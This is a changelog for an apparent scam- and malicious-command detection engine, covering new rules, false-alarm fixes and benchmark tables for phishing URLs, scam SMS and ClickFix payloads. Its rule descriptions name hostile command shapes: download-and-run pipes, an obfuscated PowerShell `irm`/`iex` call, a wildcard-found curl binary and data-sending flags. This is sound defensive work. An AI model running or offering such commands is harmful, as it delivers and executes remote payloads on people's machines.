| PhiUSIIL phishing URLs caught, test half (45,229) | 3,526 | 3,610 |
| PhiUSIIL honest URLs flagged, test half (67,062) | 49 | 49 |
| OpenPhish 2026 phishing links caught, held out (17,801) | 3,341 | 3,345 |
| IMC25 reported scam texts flagged, test half (12,307) | 3,884 | 3,886 |
| Atomic Red Team commands at high or above, test half (781) | 67 | 68 |
| ClickFix Command Catalog at high or above, held out (52) | 38 | 39 |
| NL2Bash + tldr honest commands flagged, test half (21,102) | 53 | 53 |
| **Honest installers, third set, at high or above (held out, 50)** | **13** | **14** |

- No honest set got a new false alarm at medium or above, except one more honest command in the held-out installer set (47 to 48 of 50 asked about, 13 to 14 stopped). It was not inspected, so the set stays held out; the likely cause is the new download-then-run or wrapper patterns.
- On the dev half the IPFS content-id check alone added 634 phishing URLs with no new false alarm; the test half gained 84, because the split keeps whole domains together and most IPFS phishing sat on a few gateways.
- The scam-text rules cover campaigns from 2025 that the datasets (collected earlier) barely contain, so their gain here is small (+2); they are tested with positive and negative examples in `test/rule-cases.ts`.

## [0.1.14] - 2026-12-04

Honest install commands from projects the engine does not know are no longer rated like an attack. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Changed (commands)

- New finding `cmd.unlisted-installer` (medium): "Downloads and runs an install script from {host}". Until now every `curl … | sh`, `sh -c "$(curl …)"` or `irm … | iex` from a project missing from the installer list was **high**, the same as a ClickFix payload, so the paste guard replaced the clipboard and the agent guard blocked it. It now gets this medium finding instead when all of the following hold:
  - the only findings are the download-and-run ones (pipe to a shell, `irm | iex`, execution-policy bypass, TLS setup, a `.ps1`/`.sh` address);
  - every address is on one registrable domain, uses https or no scheme, has no IP address, port, query, long hex id or UUID, and is not shared hosting (GitHub raw files, cloud storage, tunnels, site builders, paste sites);
  - an address names an install script: in the file name (`install.sh`, `linux-installer.sh`, `get-cli`, `elan-init.sh`, `launch`) or as the label directly on the domain (`get.k0s.sh`, `install.zerotier.com`, `sh.rustup.rs`);
  - nothing in the command sends data (`curl -d`, `-F`), skips certificate checks (`-k`, `--insecure`), hides output or runs in the background (`>/dev/null`, `>nul`, `nohup`, `disown`), ends with `exit`, goes through `cmd /c`, hides a window, decodes text or carries "verify you are human" wording.
- This is a shape, not a reputation. An attacker can name a script `install.sh` on their own domain; that is why the level stays medium (the apps ask) and the wording tells the reader to run it only if they copied it from the project's own site.
- Bare addresses (`curl https://pkgx.sh | sh`) stay high: the address alone does not say "installer", and ClickFix payloads look like that.
- Translations of the new finding in all seven languages (machine translation).

### Added (benchmark)

- `bench/legit-installers-3.json`: a third set of 50 honest install commands (35 Unix, 15 Windows) from projects not in the first two sets or the installer list, each matched word for word on its official page, collected before the rule was frozen and run once. The second set is now a tuning set.
- Command datasets also report how many rows are rated **high or above**, the level at which the paste guard and the agent guard stop a command. "Flagged" (medium or above) does not show this change, because medium is still flagged.

### Measured

Tuned on the first two installer sets with the installer list removed and on the dev half of the ClickFix Observer templates; the held-out sets were run once after the freeze (`bench/results/holdout-0.1.14.json`, `test-0.1.14.json`).

| High or above | 0.1.13 | 0.1.14 |
|---|---:|---:|
| **Third installer set, 50 honest commands never seen (held out)** | **47 (94%)** | **13 (26%)** |
| ClickFix Observer, unread half, 399 attack payloads (held out) | 353 | 353 |
| ClickFix Command Catalog, 52 attack techniques (held out) | 39 | 38 |
| Atomic Red Team test half, 781 | 67 | 67 |
| NL2Bash + tldr test half, 21,102 honest | 35 | 34 |

- Medium or above ("flagged") is unchanged on every dataset, test and held-out: 47 of 50 honest installers are still asked about; none is passed silently.
- One Command Catalog technique went from high to medium. It is still flagged; it was not inspected, so that set stays held out.
- On the dev half the ClickFix Observer payloads were untouched: about 500 of them are `irm '<domain>/<16 hex digits>'|iex`, which has no install word and has a hex id.

## [0.1.13] - 2026-12-03

More French and Spanish scam texts recognised, and the first false-alarm checks for those two languages. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- French: Chronopost-style parcel texts ("problème d'acheminement", "aucun affranchissement", "livraison interrompue", "échec de livraison"), fake ANTAI fines ("vous avez une contravention à payer ... veuillez la régler via"), refund lures ("vous avez droit à un remboursement", "formulaire de remboursement"), and the account signals "mettre vos informations à jour", "suspension de vos droits", "restriction sur votre compte", "vos services prendront fin".
- Spanish: "un dispositivo no autorizado se ha conectado", "a partir del ... no podrá utilizar su cuenta", "nueva sistema de seguridad", Colombian "clave dinámica ... actívela de inmediato aquí", "toque el enlace para cancelar", Correos "tasas de aduanas" and "paquete temporalmente bloqueado", "recibir la devolución", "expiración de credenciales".
- "Si no lo reconoce" counts only when the message then asks you to verify, confirm or click. "Si no la reconoces, llama al 900 ..." ends nearly every honest card alert in Spain and is left alone.
- English: `msg.reward-points-cash` also covers "credit card points worth INR", "rewards coins ... convert in cash" and "redeem in cashback by clicking".
- The new account signals are low on their own; they become a warning with a link or a number to call, through the existing combos.

### Added (benchmark)

- MASSIVE Spanish and French (the same CC BY 4.0 source as the other four languages).
- 32 honest French and Spanish service messages written by hand before the rules (`bench/honest-service-sms.json`): parcel notices, card alerts that say "if this was not you, call ...", a rejected direct debit, a refund paid by the tax office, a planned power cut.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.13.json`).

| IMC25 scam texts warned | Dev half | Test half (95% interval) |
|---|---:|---:|
| French, 0.1.12 → 0.1.13 | 20.1% → 33.0% of 437 | 22.5% → 35.9% (31.6–40.5) of 448 |
| Spanish | 25.1% → 30.1% of 1,624 | 23.3% → 27.6% (25.5–29.8) of 1,650 |
| English | 33.3% → 34.3% of 7,701 | 33.1% → 34.0% (33.0–35.1) of 7,739 |
| All languages | 30.5% → 32.3% of 12,261 | 29.9% → 31.6% (30.7–32.4) of 12,307 (29.7% without the rows only the link rule flags) |

| Honest messages warned | Dev half | Test half |
|---|---:|---:|
| MASSIVE everyday sentences, six languages | 0 of 8,851 | 0 of 8,744 |
| Every other honest public set | no change | no change |
| Hand-written French and Spanish service messages (32) | 3 with 0.1.12 rules, 3 with 0.1.13 | dev only |

The three hand-written honest messages that are warned were warned before 0.1.13 too: two genuine card alerts that end with "if this was not you, call ..." (the scam says the same), and a La Poste "votre colis n'a pas pu être livré" notice, which `msg.delivery-fee` treats as it treats the English "could not be delivered".

## [0.1.12] - 2026-12-03

Three scam families common in India, and three false alarms on honest Indian messages removed. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- `msg.kyc-block` (medium): "your account is blocked / will be suspended, update your KYC / PAN card" (the SBI and YONO texts). It counts as an account threat, so with a link or a number to call the existing combos make it high.
- `msg.power-cutoff` (medium): "your electricity will be disconnected tonight at 9.30 pm, your bill was not updated, call our electricity officer".
- `msg.reward-points-cash` (medium): "your reward points worth Rs 4,987 expire today, kindly redeem in cash, click here".
- All three are translated into the seven languages (machine translation).

### Fixed

- `msg.toll` no longer warns on the word "FASTag" alone. Indian drivers get an honest FASTag SMS at every toll plaza; the FASTag scams in the dev half are all caught by other rules.
- `msg.authority-threat` no longer treats "your Aadhaar was used" as a police threat. "Your Aadhaar was used for authentication" is UIDAI's routine notice.
- `msg.prize` no longer warns on "your reward points expire, redeem them": banks send that as an honest reminder. Only the cash-and-link form is warned (`msg.reward-points-cash`).

### Added (benchmark)

- 24 honest Indian English service messages written by hand (`bench/honest-service-sms.json`, `en-in`): KYC and PAN reminders (one of them an honest account freeze), planned power cuts, a disconnection notice, reward-point reminders and bank alerts. They were written before the new rules. The only Indian SMS set found with an honest class (CloveAI/india-spam-sms, MIT) is generated from templates, so it was not added.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.12.json`).

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| IMC25 English scam texts warned, 0.1.11 | 26.8% of 7,701 | 26.8% of 7,739 |
| IMC25 English scam texts warned, 0.1.12 | 33.3% | 33.1% (32.1–34.2) |
| IMC25 all languages, 0.1.11 → 0.1.12 | 26.5% → 30.5% | 25.9% → 29.9% of 12,307 (24.0% → 28.0% without the rows only the link rule flags) |
| Honest messages warned in every public set (UCI, Mishra & Soni, MOZ-Smishing, Rahmi, MASSIVE) | no change | no change |
| Hand-written honest Indian messages warned (24) | 4 with 0.1.11 rules, 1 with 0.1.12 | dev only |

The one hand-written honest message still warned is a real-style bank debit alert, "Not you? Call 1800 ...": a scam that says the same is worded the same. No public set of real honest Indian bank SMS was found, so the false-alarm rate on Indian bank and utility messages is not measured.

## [0.1.11] - 2026-12-03

Fewer false alarms from "send the money to this other number", and every message warning now shown in all seven translated languages. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Changed (messages)

- `msg.pay-other-name` is now **low** (weight 20, was medium 35). On its own, "send it to this number, it comes in the name of X" is also how honest people tell each other where to pay, and it flagged 1.3 to 1.8% of honest Mozambican SMS.
- New combo `msg.combo.pay-redirect` (medium 45) when the payment instruction comes with an excuse: the usual number or account "has a problem" or reached its limit, "do not send it to that number", "it is better to send it here", or the receipt "will come in the name of" someone else. Portuguese and Indonesian (the Indonesian "this is the account, a/n ..." form counts as both parts). The signal rule is `msg.pay-redirect-reason` (silent).

### Added (translations)

- The 33 message warnings that were still shown in English (titles and details, for example `msg.brand-link-mismatch`, `msg.pay-other-name`, the family, job and investment combos) are translated into Spanish, French, Portuguese, Arabic, Hindi, Urdu and Indonesian, and so are the explanations of `msg.gift-card`, `msg.remote-access` and `msg.apk-install`. Machine translation, like the rest of these files; it needs native review.
- A test now fails if a visible message warning has an English title or explanation but no translation in one of the seven languages.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.11.json`). Only MOZ-Smishing changed.

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| MOZ-Smishing, honest messages warned (medium or above), 0.1.10 | 12 of 909 (1.32%) | 16 of 887 (1.80%, 1.11–2.91) |
| MOZ-Smishing, honest messages warned, 0.1.11 | 5 of 909 (0.55%) | 10 of 887 (1.13%, 0.61–2.06) |
| MOZ-Smishing, scam messages warned, 0.1.10 | 234 of 283 (82.7%) | 217 of 267 (81.3%, 76.2–85.5) |
| MOZ-Smishing, scam messages warned, 0.1.11 | 173 of 283 (61.1%) | 148 of 267 (55.4%, 49.4–61.3) |

This is a trade, not a free gain: 6 fewer false alarms cost 69 scam messages that are no longer warned at medium. Those messages still get the low-level note from `msg.pay-other-name`. Every other dataset gave the same counts as 0.1.10.

## [0.1.10] - 2026-12-03

The first false-alarm measurements for Dutch, German, Italian and Portuguese, a rule for "send the money to this other number", and 25 European and Brazilian companies in the brand list. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (benchmark)

- **MOZ-Smishing** (2,009 legitimate and 552 smishing SMS in Portuguese, crowd-sourced in Mozambique; licence as stated on its card). It is the only public set found with real honest SMS in one of the four languages, and its honest half is full of genuine mobile-money and bank messages.
- **MASSIVE**, test part, Dutch, German, Italian and Portuguese (CC BY 4.0): short everyday sentences written by people. A weak stand-in for honest messages; they are not SMS and hold no bank, parcel or code notices.
- `bench/honest-service-sms.json`: 60 honest service messages (parcel notices, one-time codes, bank and operator notices) in the four languages, **written by hand** by the maintainers because no public set exists. Dev only; too few for a rate.
- No public set of honest SMS in Dutch, German or Italian was found (searched 2026-12-03).

### Added (messages)

- `msg.pay-other-name` (medium): the message gives a number or account to send money to and says whose name will appear ("manda o valor para este nr ..., vem em nome de ...", "transfer ke rekening BRI a/n ..."). Portuguese and Indonesian. Almost all scam messages in MOZ-Smishing are this one family, and 0.1.9 warned on 2% of them.

### Added (brands)

- 25 companies with domains read from each company's own site on 2026-12-03: PostNL, Rabobank, ING, ABN AMRO, Belastingdienst, DigiD, CJIB, KPN, bpost, KBC, Belfius, itsme, Deutsche Bank, Commerzbank, Swiss Post, Poste Italiane, Intesa Sanpaolo, BPER, INPS, Agenzia delle Entrate, CTT, Caixa Geral de Depósitos, Millennium bcp, Novo Banco, Caixa Econômica Federal. DHL gained the Deutsche Post domains. They count for the look-alike link checks and for `msg.brand-link-mismatch` ("[PostNL] ... volg uw pakket via: <another site>").
- Left out on purpose: Sparkasse and Volksbank (hundreds of local bank domains and no central list, so every real local bank site would be flagged), Postbank, Telekom and UniCredit (names shared with other real companies), MB WAY (domain not confirmed).

### Fixed

- `msg.delivery-fee` no longer fires on a German "Paket konnte nicht zugestellt werden, liegt in der Filiale bereit" (no fee, no link). `msg.tax-refund` no longer fires on an INPS notice that a pension payment is available. Both were found with the hand-written honest messages.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.10.json`).

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| MOZ-Smishing, scam messages warned, 0.1.9 rules | 6 of 283 (2.1%) | not run |
| MOZ-Smishing, scam messages warned, 0.1.10 | 234 of 283 (82.7%) | 217 of 267 (81.3%, 76.2–85.5) |
| MOZ-Smishing, honest messages warned, 0.1.9 rules | 1 of 909 (0.11%) | not run |
| MOZ-Smishing, honest messages warned, 0.1.10 | 12 of 909 (1.32%) | 16 of 887 (1.80%, 1.11–2.91) |
| MASSIVE everyday sentences, Dutch / German / Italian / Portuguese, warned | 0 of 5,898 | 0 of 5,838 (0.00–0.07%) |
| Hand-written honest service messages (60), warned | 3 with 0.1.9 rules, 1 with 0.1.10 | dev only |
| Rahmi & Wibisono, Indonesian fraud SMS warned | 42.1% → 51.3% | 44.8% → 48.6% of 183 |
| IMC25, Dutch | 45.7% → 49.7% | 44.3% → 49.8% of 800 |
| IMC25, all languages | 26.1% → 26.5% | 25.5% → 25.9% of 12,307 (24.0% without the 233 rows only the link rule flags) |
| Honest web addresses warned (PhiUSIIL legitimate + Tranco) | 194 → 194 of 117,650 | 237 → 242 of 117,114 |

Plainly:

- **The Dutch, German, Italian and Portuguese patterns of 0.1.9 did not fire on ordinary sentences** (0 of 11,736 across both halves). That is not the same as honest SMS: the stand-in has no bank or parcel notices.
- **`msg.pay-other-name` costs false alarms.** On honest Mozambican SMS the rate went from 0.11% to 1.3–1.8%. The flagged honest messages use the same words as the scam ones ("send the amount to this number, it is in the name of ..."); the words alone cannot tell them apart. The warning asks the person to call back on a known number before paying.
- **Messages that read exactly like bank fraud alerts are flagged even when genuine** ("purchase approved ... if you do not recognise it, call 4004 0001"; "your card will be cancelled and replaced, contact ..."). One hand-written and one real honest message are in this group.
- **The new brands added 5 false alarms on honest web addresses** on the test half (237 to 242 of 117,114), and 44 more phishing addresses caught. The 5 on the dev half were looked at and fixed; the test-half ones were not looked at, by the protocol.
- Honest transactional SMS in Dutch, German and Italian are still measured only by 45 hand-written messages.

## [0.1.9] - 2026-12-03

Message rules for Dutch, German and Italian (new), more for Portuguese, Arabic and Indonesian, and a rule that judges the link together with the company a message says it is from. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- **Dutch, German and Italian** patterns, written from the dev half of IMC25, in `msg.account-threat`, `msg.delivery-fee`, `msg.tax-refund`, `msg.authority-threat`, `msg.new-number`, `msg.family-greeting`, `msg.prize`, `msg.urgency`, `msg.money-request`, `msg.job-scam` and `msg.callback-number`. The families they cover:
  - Dutch: "uw betaalpas vervalt, vraag gratis een nieuwe aan", "voorkom blokkade", "in de quarantainezone geplaatst", fake bailiff and tax-debt texts ("openstaande schuld ... conservatoir beslag ... betaal via iDeal"), "u ontvangt nog een teruggave", "Hallo mama, mijn telefoon is kapot".
  - German: "Ihr pushTAN-Verfahren läuft ab", "Konto eingeschränkt", "Zahlung abgelehnt", customs-fee parcel texts ("Zollgebühr"), "Hallo Mama, mein Handy ist kaputt".
  - Italian: "risulta un'anomalia sul suo conto", "per evitare il blocco", "se non sei tu", INPS payment texts, "riprogrammare la consegna".
- **Portuguese** (Brazil and Portugal, with and without accents): "evite o bloqueio", "atualizacao cadastral pendente", "compra aprovada ... caso nao reconheca", parcels held at the distribution centre. **Arabic**: account stopped "for not updating", extra-salary job texts. **Indonesian**: text-speak prize notices ("m-dptkan hadiah", "u/info klik").
- `msg.brand-link-mismatch` (medium): the message speaks as a known company ("DHL: ...", "your Netflix account", "HSBC Alert - ...") and its link goes to a site that is not one of that company's. This is the first message rule that needs no scam wording at all, for texts such as "DHL: your parcel arrives today: <link>". It does not fire when the link goes to any known company's own site, when the link is a shortener (the destination is unknown), or when the message has no link. A company name that only opens the text must look like a sender label ("DHL:", "[PayPal]"), so "Grab your gift" and "Apple pie recipe" are not read as a company speaking.

### Changed

- `brandsClaimedInText` (internal) takes a `strict` flag for the sender-label form described above. The sender checks (`msg.sender-mismatch`, `msg.sender-freemail`) are unchanged.
- `bench/public.ts` prints, for IMC25, how many flagged rows have `msg.brand-link-mismatch` as their only finding of level medium or above. IMC25 hides every link, so on that data the rule cannot be checked (see BENCHMARKS.md).

### Measured

Share of real reported scam messages that get a warning (level medium or above). Rules were written from the dev half only; the test half was run once after the rules were frozen (`bench/results/test-0.1.9.json`).

| Data (scam messages) | 0.1.8, dev half | 0.1.9, dev half | 0.1.8, test half | 0.1.9, test half (95% interval) |
|---|---:|---:|---:|---:|
| IMC25, Dutch | 0 of 782 | 45.7% | 2 of 800 | 44.3% of 800 (40.8–47.7) |
| IMC25, Italian | 0 of 272 | 32.4% | 1 of 265 | 30.6% of 265 (25.3–36.4) |
| IMC25, Portuguese | 3 of 127 | 40.2% | 3 of 121 | 23.1% of 121 (16.5–31.4) |
| IMC25, German | 2 of 311 | 26.0% | 2 of 284 | 20.4% of 284 (16.1–25.5) |
| IMC25, Arabic | 3 of 29 | 5 of 29 | 0 of 26 | 0 of 26 |
| IMC25, Indonesian | 4.9% | 9.3% | 8.1% | 12.8% of 172 |
| IMC25, English | 25.4% | 26.8% | 25.4% | 26.7% of 7,739 (25.8–27.7) |
| IMC25, Spanish | 22.4% | 24.9% | 20.5% | 23.2% of 1,650 (21.2–25.3) |
| IMC25, French | 18.8% | 19.9% | 18.5% | 22.3% of 448 (18.7–26.4) |
| IMC25, Hindi; Urdu | 11.7%; 11 of 34 | same | 10.7%; 13 of 37 | same |
| IMC25, all languages | 20.0% | 26.1% | 19.8% | 25.5% of 12,307 (24.7–26.2) |
| IMC25, all languages, without the rows only the new link rule flags | 20.0% | 24.7% | 19.8% | 24.0% (2,952 of 12,307) |
| Rahmi & Wibisono, fraud | 30.3% | 42.1% | 30.1% | 44.8% of 183 (37.8–52.0) |

False alarms on honest messages, test half, are the same rows as in 0.1.8: UCI SMS 3 of 2,249, Mishra & Soni 3 of 2,399, Indonesian normal SMS 1 of 283, Indonesian promotions 1 of 129. No URL or command result changed.

What is **not** shown by these numbers:

- **False alarms in Dutch, German, Italian and Portuguese are not measured.** There is no public set of honest SMS in these languages in the benchmark; the honest sets are English and Indonesian. The new patterns are checked only against hand-written ordinary sentences in `test/rule-cases.ts`.
- **The link rule cannot be checked on IMC25.** The dataset hides every link and the loader puts a neutral one back, so the rule fires on every row that speaks as a known company and has a link, including genuine messages whose real link was the company's own. 181 test rows are flagged only by this rule; the table gives the rate with and without them. Its false-alarm rate on honest messages with links is not measured either (the honest SMS sets hold almost no links).
- Portuguese fell from 40% on the dev half to 23% on the test half, and Arabic from 5 of 29 to 0 of 26: for those two the patterns were fitted to few messages.
- The message rules alone still miss about three of four real scam texts.

## [0.1.8] - 2026-12-03

First measurement of the message rules on real reported scam messages outside English, and a tuning round on what it showed. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (benchmark)

- Two public datasets in `bench/datasets.json`: **IMC25 smishing** (CC BY 4.0; 33,869 SMS that people reported as scams, in more than 30 languages, no honest class) and **Rahmi & Wibisono Indonesian SMS** (CC BY-SA 4.0; 1,143 messages: normal, fraud, promotion). Both are split in two by hash; rules were tuned on the dev half only.
- The IMC25 authors replaced every link and phone number with a placeholder. The loader puts a neutral link or number back, so "is there a link?" works as on the real message; rules that judge the link itself still see nothing.

### Added (messages)

- `msg.combo.prize-callback` (high): a prize or an approved grant **and** a number to call. Covers the Pakistani "Jeeto Pakistan" and "BISP / Ehsaas 8171 aid approved, call this number" texts in Urdu script and Roman Urdu, and Indonesian "resmi terpilih mendapatkan hadiah ... hub. 08..." texts.
- `msg.callback-number` now also reads Spanish, French, Portuguese, Indonesian, Arabic, Urdu and Roman Urdu (where the number comes before the verb).
- `msg.account-threat`: fake security alerts ("if this was NOT you, visit ...", "a login attempt", "paired a new device", "payee request"), service-cut threats ("will be blocked / disconnected"), "KYC / documents pending", and the same families in Spanish and French (also "carte vitale", "mettre à jour vos informations"), Roman Urdu "BVS tasdeeq".
- `msg.delivery-fee`: "waiting for delivery", "at your local depot since nobody answered", "cannot find your address", duty and taxes; Spanish "pago de aduanas"; French.
- `msg.toll`: French fine and late-payment texts (ANTAI, Crit'Air). `msg.tax-refund`: "unclaimed refund", French "remboursement ... en attente".
- `msg.prize`: reward points that "expire", "claim your 100 dollars", "registration charge"; Indonesian text-speak.
- `msg.new-number` and `msg.money-request`: Indonesian "nomor baru", "belikan pulsa", "transfer ke rekening".

### Measured

Share of real reported scam messages that get a warning (level medium or above). Dev half before and after; test half run once after the rules were frozen.

| Data | 0.1.7, dev half | 0.1.8, dev half | 0.1.8, test half (95% interval) |
|---|---:|---:|---:|
| IMC25, English | 19.3% | 25.4% | 25.4% of 7,739 (24.5–26.4) |
| IMC25, Spanish | 3.9% | 22.4% | 20.5% of 1,650 (18.7–22.6) |
| IMC25, French | 4.1% | 18.8% | 18.5% of 448 (15.2–22.4) |
| IMC25, Urdu and Roman Urdu | 0 of 34 | 11 of 34 | 13 of 37 (35.1%, 21.8–51.2) |
| IMC25, Hindi | 10.4% | 11.7% | 10.7% of 84 |
| IMC25, Indonesian | 0.6% | 4.9% | 8.1% of 172 |
| IMC25, Arabic | 3 of 29 | 3 of 29 | 0 of 26 |
| IMC25, all languages | | | 19.8% of 12,307 (19.1–20.5) |
| Rahmi & Wibisono, fraud | 10.5% | 30.3% | 30.1% of 183 (23.9–37.1) |

False alarms on honest messages, test half: UCI SMS 3 of 2,249 (0.13%), Mishra & Soni 3 of 2,399 (0.13%), Indonesian normal SMS 1 of 283 (0.35%), Indonesian promotions 1 of 129. On the dev half they did not change (2 of 2,268, 2 of 2,434, 0 of 285).

What this means, plainly: **the message rules alone still miss about four of five real scam texts.** Reasons seen in the data: many rows have no link left at all (the placeholder tool removed it or mislabelled it), some reported rows are marketing or genuine alerts, German, Dutch, Italian, Portuguese and Arabic have almost no rules, and a rule engine cannot know that a plain "your parcel is on its way: link" is fake without judging the link, which this dataset hides. The test halves of UCI and Mishra & Soni have now been run several times and are no longer untouched.

## [0.1.7] - 2026-12-03

Fake support alerts and the long investment con. The public API is unchanged; verdict changes are listed below and recorded in the golden outputs.

### Added (pages)

- `page.combo.support-scam` (high): a page that says your computer is infected or locked **and** gives a support number to call (tech-support scam). Built from `page.scare-alert` (low; "your computer has been locked", "Trojan spyware alert", "Windows Defender Security Center", "error code #…"), `page.support-call` (context only) and `page.dont-close` (low; "do not close this window or restart"). English, Spanish, Portuguese, French, German, Italian, Indonesian and Japanese. "If your computer is infected, call us" (help text) is not a claim.
- Advice `advice.page.no-call` and `advice.page.close-tab`, translated.

### Added (messages: whole chats)

- `msg.combo.long-con` (high): a pasted chat that shows a new contact (wrong number, moved to another app), investment talk (platform, inside tips, "I made $4,200 today") and a money step (start small, add more, pay to withdraw, crypto) together. The single stages are weak on their own: `msg.stranger-opener`, `msg.invest-talk`, `msg.small-start` (low) and `msg.deposit-pressure` (medium: "take a loan and invest").
- `analyzeMessage` already reads up to 100,000 characters, so a whole exported chat can be passed as one text; no new function is needed.

### Measured

- No new false alarms on the honest text messages of the dev split (2 of 2,268 and 2 of 2,434, as before). One existing golden verdict changed and stayed low.
- **Not measured:** real support-scam pages and real scam chats. No open, labelled set of either was found; the rules come from published descriptions (FTC, vendor write-ups) and from made-up examples in the rule tests.

## [0.1.6] - 2026-12-03

Message rules for the scams with the largest reported losses. The public API is unchanged; verdict changes are listed below and recorded in the golden outputs.

### Added (messages)

- `msg.withdrawal-fee` (high): "pay a tax / fee / deposit to withdraw or unlock your money" (fake trading platforms, task scams, prize fees).
- `msg.safe-account` (high): "move your money to a safe account" (bank and police impersonation). A warning that says banks *never* ask this is not flagged.
- `msg.bank-coaching` (high): "if the bank asks, say it is for …", "do not trust your bank".
- `msg.task-scam` (medium): prepaid tasks, orders for commission, "recharge to continue".
- `msg.apk-install` (medium): an Android app file (`.apk`) in a message, or "allow unknown sources". With an invitation, fine, parcel, prize or warning it becomes `msg.combo.apk-lure` (high): the "wedding invitation.apk" and "e-challan.apk" campaigns.
- `msg.secrecy` (low): "do not tell anyone", "stay on the call". With a payment, code or police story it becomes `msg.combo.secrecy-payment` (high). The standard "never tell this code to anyone" line of a real one-time-code message is skipped.
- **Urdu** patterns for the first time (account blocked, code request, prize, parcel, police case, new number, job offers, guaranteed profit) and **Arabic** patterns for the same rules; more Indonesian (code request, arrest letter, daily profit) and Roman Hindi/Urdu.
- `msg.remote-access` in Spanish, Portuguese, French, Indonesian, Hindi/Urdu and Arabic; `msg.authority-threat` sees "a parcel in your name contains drugs" and "money laundering case"; `msg.move-to-chat` sees "join our Telegram group".
- Translations of the new high-level findings in all seven languages (machine translations, as before).

### Measured

- No new false alarms: 2 of 2,268 and 2 of 2,434 honest text messages flagged in the dev split, the same as 0.1.5.
- **Not measured:** how many real scam messages of these kinds the rules catch. The public SMS sets are English spam from 2012 and contain none of these scripts; detections there are unchanged (37 of 316, 59 of 211). No open, labelled set of Urdu, Arabic or Indonesian scam messages was found. The patterns were written from published descriptions of the scams and are unreviewed by native speakers.

## [0.1.5] - 2026-12-03

Roadmap release. The public API is unchanged. Verdict changes are listed below, have rule test cases and are recorded in the golden outputs.

### Added (commands)

- `cmd.ps.built-command-name` (high): the command name is glued together from pieces or character codes and then run (`&('ir'+'m') … | &('ie'+'x')`).
- `cmd.ps.stdin-exec` (medium): output piped into a new PowerShell or cmd (`irm … | powershell -`, `curl … | cmd`).
- `cmd.win.wildcard-binary` (high): a program found by wildcard and run (`for %c in (c?rl.?xe) do @%c …`).
- `cmd.win.start-exe` also sees `Start-Process $file`; `cmd.ps.hidden-window` also sees `ShowWindow($h, 0)`.
- 44 more known installers (SDKMAN!, zoxide, Pi-hole, Foundry, GHCup, Zed, rclone, pixi, Pulumi, chezmoi, Oh My Posh, aider, …). Each address was checked against the project's own install page.

### Changed (links)

- Web-archive links (`web.archive.org`, `archive.ph`, `archive.today`, `archive.is`) are judged by the page they wrap: an archived `paypal.com/signin` is fine, an archived look-alike is still reported.
- Official domains: `google.org` (served by Google's name servers) and `santanderbank.com` (linked from santander.com). `adobedtm.com` and `behance.net` stay unlisted.

### Benchmarks

- The ClickFix Observer payloads are now split by template: one half may be read for tuning, the other stays unread. A second, held-out set of 50 legitimate install commands (`bench/legit-installers-2.json`).
- Unread half of the ClickFix templates: 88.5% → 89.2% of payloads flagged (33 of 44 templates). Half used for tuning: 98.9%.
- Second installer set, run once before any change: **39 of 50 honest install commands flagged**. After adding their hosts to the list: 1 of 50. See BENCHMARKS.md for what that does and does not show.
- Earlier test sets are unchanged, except PhreshPhish false alarms 98 → 96.

## [0.1.4] - 2026-12-03

Roadmap release. The public API is unchanged. Verdict changes are listed below, have rule test cases and are recorded in the golden outputs.

### Added

- `secret.generic-key` (medium): a name containing "key", "secret" or "token" with a long machine-made value (`Key = 90851933d4d3…`, `"session_token": "Wblj06fd…"`). Public keys, ids, fingerprints, counting test vectors (`000102…`) and word labels are skipped. Tuned on the CredData dev half; test half recall 33.9% → 41.3% at 73.1% precision.
- Held-out benchmark split (`bench:public -- --split holdout`): ClickFix Observer report payloads (931), a ClickFix command catalog (52), ClickGrab reports after 2026-02, the OpenPhish feed of 2026 (17,801 links) and 60 legitimate install commands (`bench/legit-installers.json`). Run once with the 0.1.3 rules before any change.
- Benign links from legitimate e-mail (SpamAssassin ham corpus) in the dev and test splits.
- `bench:creddata -- --missed <n>`: sample missed credentials from the dev half.

### Changed (links)

- `url.email-in-url` is a warning (medium) when the fragment is only an e-mail address or its Base64 form (`…/login#you@example.com`); it now also sees an address as the last part of the path (low).
- `url.embedded-url` also follows a whole link inside the path (`/go/https://example.net/x`).
- "gmail" counts as the brand only at the start of a word (`enigmail`, `checkingmail` are fine).
- Official domains from public registry (RDAP) records: `images-amazon.com`, `a2z.com`, `citibankonline.com`, `capitaloneshopping.com`. `google.org`, `santanderbank.com`, `adobedtm.com` and `behance.net` stay unlisted: their registrant is hidden.

### Results (BENCHMARKS.md)

- Fresh data: 93.4% of 931 ClickFix payloads flagged (50 of 76 templates), 18.7% of 2026 phishing links, 0.04% of legitimate e-mail links, 19 of 60 legitimate install commands.
- PhreshPhish test split: phishing links flagged 6.9% → 7.5%, false alarms 102 → 98 (third run of this data).

## [0.1.3] - 2026-12-03

False-alarm release. The public API is unchanged. Verdicts change only as listed; every change has rule test cases and the golden outputs were updated on purpose. Tuned only on the public dev split, the PhreshPhish train split and the CredData dev half; before / after numbers are in BENCHMARKS.md.

### Changed (links)

- Official domains with a source: all Google search domains from `https://www.google.com/supported_domains` (`google.com.tw`, `google.am`, …) and Microsoft cloud domains from the Microsoft 365 endpoint lists (`onmicrosoft.com`, `azure.net`, `office365.us`, `sharepoint.cn`, …).
- A brand keyword no longer counts inside an unrelated word (`amazonas`, `revolution`, `openair`), and `icloud` / `gcash` only at the start of a word (`huaweicloud`, `t1cloud` are fine). Generic keywords (`messenger`, `appstore`) need an action word such as "login" beside them.
- Domains that are a brand's whole name on another ending (`cloud.com`) and infrastructure labels (`yastatic.net`) are no longer look-alikes. Google's own country domains are no longer "brand domain in a subdomain".
- Brand names in subdomains of fan, download and review sites (`roblox.fandom.com`) are ignored.
- `url.executable-path`: a path ending in `.com` is no longer a program file (it is nearly always a domain name on a review or coupon site).
